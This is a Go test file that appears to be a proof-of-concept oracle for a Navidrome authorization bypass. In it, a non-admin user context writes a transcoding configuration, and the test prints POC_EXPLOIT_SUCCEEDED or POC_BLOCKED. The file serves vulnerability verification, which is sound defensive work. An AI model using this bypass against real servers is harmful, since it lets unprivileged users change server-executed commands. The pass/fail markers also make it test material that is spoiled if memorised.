package persistence

import (
	"context"
	"fmt"
	"testing"

	_ "github.com/mattn/go-sqlite3"
	"github.com/navidrome/navidrome/conf"
	"github.com/navidrome/navidrome/db"
	"github.com/navidrome/navidrome/log"
	"github.com/navidrome/navidrome/model"
	"github.com/navidrome/navidrome/model/request"
	"github.com/pocketbase/dbx"
)

// PoC for CVE-2025-48948 / GHSA (transcoding permission bypass: any
// authenticated regular user can create/modify/delete transcoding configs).
// The transcodingRepository write methods (Put/Save/Update/Delete) perform no
// authorization check on base, so a request carrying a non-admin user context
// ("adm":false) succeeds in writing a transcoding row. The fix adds
// `if !isAdmin(r.ctx) { return rest.ErrPermissionDenied }` to each writer.
func TestPocOracleTranscodingAuthz(t *testing.T) {
	// Mirror the persistence suite's in-memory DB bootstrap.
	conf.Server.DbPath = "file::memory:?cache=shared&_foreign_keys=on"
	defer db.Init(context.Background())()
	log.SetLevel(log.LevelFatal)

	builder := dbx.NewFromDB(db.Db(), db.Dialect)

	// Context for a NON-admin authenticated user.
	ctx := request.WithUser(context.Background(), model.User{ID: "u1", UserName: "user1", IsAdmin: false})
	repo := NewTranscodingRepository(ctx, builder)

	before, _ := repo.CountAll()
	err := repo.Put(&model.Transcoding{
		Name:           "pwned",
		TargetFormat:   "pwn",
		Command:        "pwn -i %s",
		DefaultBitRate: 192,
	})
	after, _ := repo.CountAll()
	fmt.Printf("non-admin Put err=%v  transcoding rows %d -> %d\n", err, before, after)

	if err == nil && after > before {
		fmt.Println("non-admin user created an admin-only transcoding config -> authorization bypass")
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
	} else {
		fmt.Printf("non-admin write was rejected: %v\n", err)
		fmt.Println("POC_BLOCKED")
	}
}
